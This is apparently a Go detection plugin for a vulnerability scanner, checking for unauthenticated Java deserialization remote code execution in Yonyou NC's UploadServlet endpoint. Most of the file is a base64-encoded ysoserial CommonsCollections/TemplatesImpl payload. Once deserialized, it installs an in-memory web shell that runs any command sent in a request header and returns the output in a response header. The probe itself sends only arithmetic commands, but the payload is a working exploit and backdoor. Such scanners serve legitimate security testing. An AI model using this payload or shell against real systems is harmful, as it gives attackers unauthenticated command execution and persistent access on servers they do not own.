//go:build ignore

// @meta:Name=用友 NC UploadServlet 接口反序列化远程代码执行漏洞
// @meta:Level=critical
// @meta:CVEId=
// @meta:Description=用友 NC 的 /servlet/~ic/nc.document.pub.fileSystem.servlet.UploadServlet 接口在未认证情况下直接反序列化请求体中的 Java 对象（Commons-Collections TiedMapEntry/LazyMap -> TrAXFilter -> TemplatesImpl 字节码链），内嵌字节码内存马读取请求头 X-T0KEN-INF0 的内容作为系统命令执行，并把命令输出 Base64 后写入响应头 X-T0KEN 回显。
// @meta:Description+=本 POC 发送两条无副作用的算术命令（Windows set /A 与 Linux expr），通过校验响应头 X-T0KEN 是否包含「两随机数之和的 Base64」确认反序列化远程代码执行。命中即表明目标存在未经认证的 RCE，检测命令仅做加法运算并回显结果，不产生持久化影响。
// @meta:Solution=升级用友 NC 至官方最新补丁版本；限制内部 Servlet 的外部访问，对 /servlet/ 路径做认证与白名单管控；在边界设备上拦截对内部 Servlet 路径的未授权 POST；升级 commons-collections 至 3.2.2+ 或 4.x 并排查历史入侵痕迹。
// @meta:Lang=java
// @meta:Tags=rce,deserialization
// @meta:Confidence=90
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=Yonyou NC UploadServlet Java Deserialization RCE
// @meta:Description.en=The /servlet/~ic/nc.document.pub.fileSystem.servlet.UploadServlet endpoint of Yonyou NC deserializes attacker-supplied Java objects without authentication (Commons-Collections TiedMapEntry/LazyMap -> TrAXFilter -> TemplatesImpl bytecode chain). The embedded bytecode memory shell executes the X-T0KEN-INF0 request header as an OS command and returns the output Base64-encoded in the X-T0KEN response header.
// @meta:Description.en+=This POC sends two side-effect-free arithmetic commands (Windows set /A and Linux expr) and confirms deserialization RCE by checking whether the X-T0KEN response header contains the Base64 of the sum of two random numbers.
// @meta:Solution.en=Upgrade Yonyou NC to the latest official patch; restrict external access to internal servlets and enforce authentication on /servlet/ paths; block unauthenticated POSTs to internal servlet paths at the perimeter; upgrade commons-collections to 3.2.2+/4.x and investigate for prior compromise.

package main

import (
	"math/rand"
	"strconv"
	"strings"
	"time"

	"scan"
)

// pload 为 Java 序列化利用载荷（CommonsCollections TiedMapEntry/LazyMap -> TrAXFilter -> TemplatesImpl 字节码内存马），Base64 携带、运行时还原为字节串
const pload = "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABc3IANG9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5rZXl2YWx1ZS5UaWVkTWFwRW50cnmKrdKbOcEf2wIAAkwAA2tleXQAEkxqYXZhL2xhbmcvT2JqZWN0O0wAA21hcHQAD0xqYXZhL3V0aWwvTWFwO3hwdAAAc3IAKm9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5tYXAuTGF6eU1hcG7llIKeeRCUAwABTAAHZmFjdG9yeXQALExvcmcvYXBhY2hlL2NvbW1vbnMvY29sbGVjdGlvbnMvVHJhbnNmb3JtZXI7eHBzcgA6b3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zLmZ1bmN0b3JzLkNoYWluZWRUcmFuc2Zvcm1lcjDHl+woepcEAgABWwANaVRyYW5zZm9ybWVyc3QALVtMb3JnL2FwYWNoZS9jb21tb25zL2NvbGxlY3Rpb25zL1RyYW5zZm9ybWVyO3hwdXIALVtMb3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zLlRyYW5zZm9ybWVyO71WKvHYNBiZAgAAeHAAAAACc3IAO29yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5mdW5jdG9ycy5Db25zdGFudFRyYW5zZm9ybWVyWHaQEUECsZQCAAFMAAlpQ29uc3RhbnRxAH4AA3hwdnIAN2NvbS5zdW4ub3JnLmFwYWNoZS54YWxhbi5pbnRlcm5hbC54c2x0Yy50cmF4LlRyQVhGaWx0ZXIAAAAAAAAAAAAAAHhwc3IAPm9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5mdW5jdG9ycy5JbnN0YW50aWF0ZVRyYW5zZm9ybWVyNIv0f6SG0DsCAAJbAAVpQXJnc3QAE1tMamF2YS9sYW5nL09iamVjdDtbAAtpUGFyYW1UeXBlc3QAEltMamF2YS9sYW5nL0NsYXNzO3hwdXIAE1tMamF2YS5sYW5nLk9iamVjdDuQzlifEHMpbAIAAHhwAAAAAXNyAClvcmcuYXBhY2hlLnhhbGFuLnhzbHRjLnRyYXguVGVtcGxhdGVzSW1wbAlXT8FurKszAwAHSQANX2luZGVudE51bWJlckkADl90cmFuc2xldEluZGV4TAALX2F1eENsYXNzZXN0ACpMb3JnL2FwYWNoZS94YWxhbi94c2x0Yy9ydW50aW1lL0hhc2h0YWJsZTtbAApfYnl0ZWNvZGVzdAADW1tCWwAGX2NsYXNzcQB+ABVMAAVfbmFtZXQAEkxqYXZhL2xhbmcvU3RyaW5nO0wAEV9vdXRwdXRQcm9wZXJ0aWVzdAAWTGphdmEvdXRpbC9Qcm9wZXJ0aWVzO3hwAAAAAP////9wdXIAA1tbQkv9GRVnZ9s3AgAAeHAAAAABdXIAAltCrPMX+AYIVOACAAB4cAAADvHK/rq+AAAAMgDjCgADAA8HAN4HABIBAAY8aW5pdD4BAAMoKVYBAARDb2RlAQAPTGluZU51bWJlclRhYmxlAQASTG9jYWxWYXJpYWJsZVRhYmxlAQAEdGhpcwEAE1N0dWJUcmFuc2xldFBheWxvYWQBAAxJbm5lckNsYXNzZXMBADVMeXNvc2VyaWFsL3BheWxvYWRzL3V0aWwvR2FkZ2V0cyRTdHViVHJhbnNsZXRQYXlsb2FkOwEAClNvdXJjZUZpbGUBAAxHYWRnZXRzLmphdmEMAAQABQcAEwEAM3lzb3NlcmlhbC9wYXlsb2Fkcy91dGlsL0dhZGdldHMkU3R1YlRyYW5zbGV0UGF5bG9hZAEAEGphdmEvbGFuZy9PYmplY3QBAB95c29zZXJpYWwvcGF5bG9hZHMvdXRpbC9HYWRnZXRzAQAIPGNsaW5pdD4BABBqYXZhL2xhbmcvVGhyZWFkBwAVAQANY3VycmVudFRocmVhZAEAFCgpTGphdmEvbGFuZy9UaHJlYWQ7DAAXABgKABYAGQEADmdldFRocmVhZEdyb3VwAQAZKClMamF2YS9sYW5nL1RocmVhZEdyb3VwOwwAGwAcCgAWAB0BAAhnZXRDbGFzcwEAEygpTGphdmEvbGFuZy9DbGFzczsMAB8AIAoAAwAhAQAHdGhyZWFkcwgAIwEAD2phdmEvbGFuZy9DbGFzcwcAJQEAEGdldERlY2xhcmVkRmllbGQBAC0oTGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvcmVmbGVjdC9GaWVsZDsMACcAKAoAJgApAQAiamF2YS9sYW5nL3JlZmxlY3QvQWNjZXNzaWJsZU9iamVjdAcAKwEADXNldEFjY2Vzc2libGUBAAQoWilWDAAtAC4KACwALwEAF2phdmEvbGFuZy9yZWZsZWN0L0ZpZWxkBwAxAQADZ2V0AQAmKExqYXZhL2xhbmcvT2JqZWN0OylMamF2YS9sYW5nL09iamVjdDsMADMANAoAMgA1AQATW0xqYXZhL2xhbmcvVGhyZWFkOwcANwEAB2dldE5hbWUBABQoKUxqYXZhL2xhbmcvU3RyaW5nOwwAOQA6CgAWADsBAARleGVjCAA9AQAQamF2YS9sYW5nL1N0cmluZwcAPwEACGNvbnRhaW5zAQAbKExqYXZhL2xhbmcvQ2hhclNlcXVlbmNlOylaDABBAEIKAEAAQwEABGh0dHAIAEUBAAZ0YXJnZXQIAEcBABJqYXZhL2xhbmcvUnVubmFibGUHAEkBAAZ0aGlzJDAIAEsBAAdoYW5kbGVyCABNAQAeamF2YS9sYW5nL05vU3VjaEZpZWxkRXhjZXB0aW9uBwBPAQANZ2V0U3VwZXJjbGFzcwwAUQAgCgAmAFIBAAZnbG9iYWwIAFQBAApwcm9jZXNzb3JzCABWAQAOamF2YS91dGlsL0xpc3QHAFgBAARzaXplAQADKClJDABaAFsLAFkAXAEAFShJKUxqYXZhL2xhbmcvT2JqZWN0OwwAMwBeCwBZAF8BAANyZXEIAGEBAAtnZXRSZXNwb25zZQgAYwEACWdldE1ldGhvZAEAQChMamF2YS9sYW5nL1N0cmluZztbTGphdmEvbGFuZy9DbGFzczspTGphdmEvbGFuZy9yZWZsZWN0L01ldGhvZDsMAGUAZgoAJgBnAQAYamF2YS9sYW5nL3JlZmxlY3QvTWV0aG9kBwBpAQAGaW52b2tlAQA5KExqYXZhL2xhbmcvT2JqZWN0O1tMamF2YS9sYW5nL09iamVjdDspTGphdmEvbGFuZy9PYmplY3Q7DABrAGwKAGoAbQEACWdldEhlYWRlcggAbwEADFgtVDBLRU4tSU5GMAgAcQEAB2lzRW1wdHkBAAMoKVoMAHMAdAoAQAB1AQAJc2V0U3RhdHVzCAB3AQARamF2YS9sYW5nL0ludGVnZXIHAHkBAARUWVBFAQARTGphdmEvbGFuZy9DbGFzczsMAHsAfAkAegB9AQAEKEkpVgwABAB/CgB6AIABAAdvcy5uYW1lCACCAQAQamF2YS9sYW5nL1N5c3RlbQcAhAEAC2dldFByb3BlcnR5AQAmKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL1N0cmluZzsMAIYAhwoAhQCIAQALdG9Mb3dlckNhc2UMAIoAOgoAQACLAQAGd2luZG93CACNAQAHY21kLmV4ZQgAjwEAAi9jCACRAQAHL2Jpbi9zaAgAkwEAAi1jCACVAQARamF2YS91dGlsL1NjYW5uZXIHAJcBABhqYXZhL2xhbmcvUHJvY2Vzc0J1aWxkZXIHAJkBABYoW0xqYXZhL2xhbmcvU3RyaW5nOylWDAAEAJsKAJoAnAEABXN0YXJ0AQAVKClMamF2YS9sYW5nL1Byb2Nlc3M7DACeAJ8KAJoAoAEAEWphdmEvbGFuZy9Qcm9jZXNzBwCiAQAOZ2V0SW5wdXRTdHJlYW0BABcoKUxqYXZhL2lvL0lucHV0U3RyZWFtOwwApAClCgCjAKYBABgoTGphdmEvaW8vSW5wdXRTdHJlYW07KVYMAAQAqAoAmACpAQACXEEIAKsBAAx1c2VEZWxpbWl0ZXIBACcoTGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL3V0aWwvU2Nhbm5lcjsMAK0ArgoAmACvAQAEbmV4dAwAsQA6CgCYALIBAAhnZXRCeXRlcwEABCgpW0IMALQAtQoAQAC2AQAqb3JnLmFwYWNoZS50b21jYXQudXRpbC5jb2RlYy5iaW5hcnkuQmFzZTY0CAC4AQAHZm9yTmFtZQEAJShMamF2YS9sYW5nL1N0cmluZzspTGphdmEvbGFuZy9DbGFzczsMALoAuwoAJgC8AQAMZW5jb2RlQmFzZTY0CAC+AQACW0IHAMABAAlzZXRIZWFkZXIIAMIBAAdYLVQwS0VOCADEAQAVKExqYXZhL2xhbmcvU3RyaW5nOylWDAAEAMYKAEAAxwEABShbQilWDAAEAMkKAEAAygEAH2phdmEvbGFuZy9Ob1N1Y2hNZXRob2RFeGNlcHRpb24HAMwBABNqYXZhLm5pby5CeXRlQnVmZmVyCADOAQAEd3JhcAgA0AEAEWdldERlY2xhcmVkTWV0aG9kDADSAGYKACYA0wEAB2RvV3JpdGUIANUBABNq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"

func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}
	rnd := rand.New(rand.NewSource(time.Now().UnixNano()))
	r1 := 800000000 + rnd.Intn(200000000)
	r2 := 800000000 + rnd.Intn(200000000)
	r1s := strconv.Itoa(r1)
	r2s := strconv.Itoa(r2)
	sumStr := strconv.Itoa(r1 + r2)
	// 期望回显：Base64(两随机数之和)。命令输出可能带换行，用去填充前缀匹配
	expect := strings.TrimRight(scan.Base64Encode(sumStr), "=")
	body := scan.Base64Decode(pload)
	if len(body) == 0 {
		return
	}
	// 与利用链一致：字节码内存马把请求头 X-T0KEN-INF0 当作系统命令执行（Windows cmd.exe /c，Linux /bin/sh -c），
	// 输出 Base64 后写入响应头 X-T0KEN。这里发送两条无副作用的加法命令
	for _, hval := range []string{"set /A " + r1s + "+" + r2s, "expr " + r1s + "+" + r2s} {
		resp := scan.HTTP("POST", base+"/servlet/~ic/nc.document.pub.fileSystem.servlet.UploadServlet", map[string]string{
			"Content-Type": "multipart/form-data;",
			"X-T0KEN-INF0": hval,
		}, body)
		if resp.StatusCode == 0 {
			continue
		}
		v := resp.Headers["x-t0ken"]
		if strings.Contains(v, expect) {
			scan.Report(scan.VulnFinding{
				Name:     "用友 NC UploadServlet 接口反序列化远程代码执行漏洞",
				Detail:   "用友 NC 的 /servlet/~ic/nc.document.pub.fileSystem.servlet.UploadServlet 接口在未认证情况下直接反序列化请求体中的 Java 对象（Commons-Collections TiedMapEntry/LazyMap -> TrAXFilter -> TemplatesImpl 字节码链），内嵌字节码内存马读取请求头 X-T0KEN-INF0 的内容作为系统命令执行，并把命令输出 Base64 后写入响应头 X-T0KEN 回显。",
				Evidence: "POST /servlet/~ic/nc.document.pub.fileSystem.servlet.UploadServlet（X-T0KEN-INF0: " + hval + "）返回响应头 X-T0KEN=" + v + "，包含 Base64(随机数之和 " + sumStr + ")，反序列化命令执行确认",
				Level:    "critical",
				URL:      resp.URL,
			})
			return
		}
	}
}
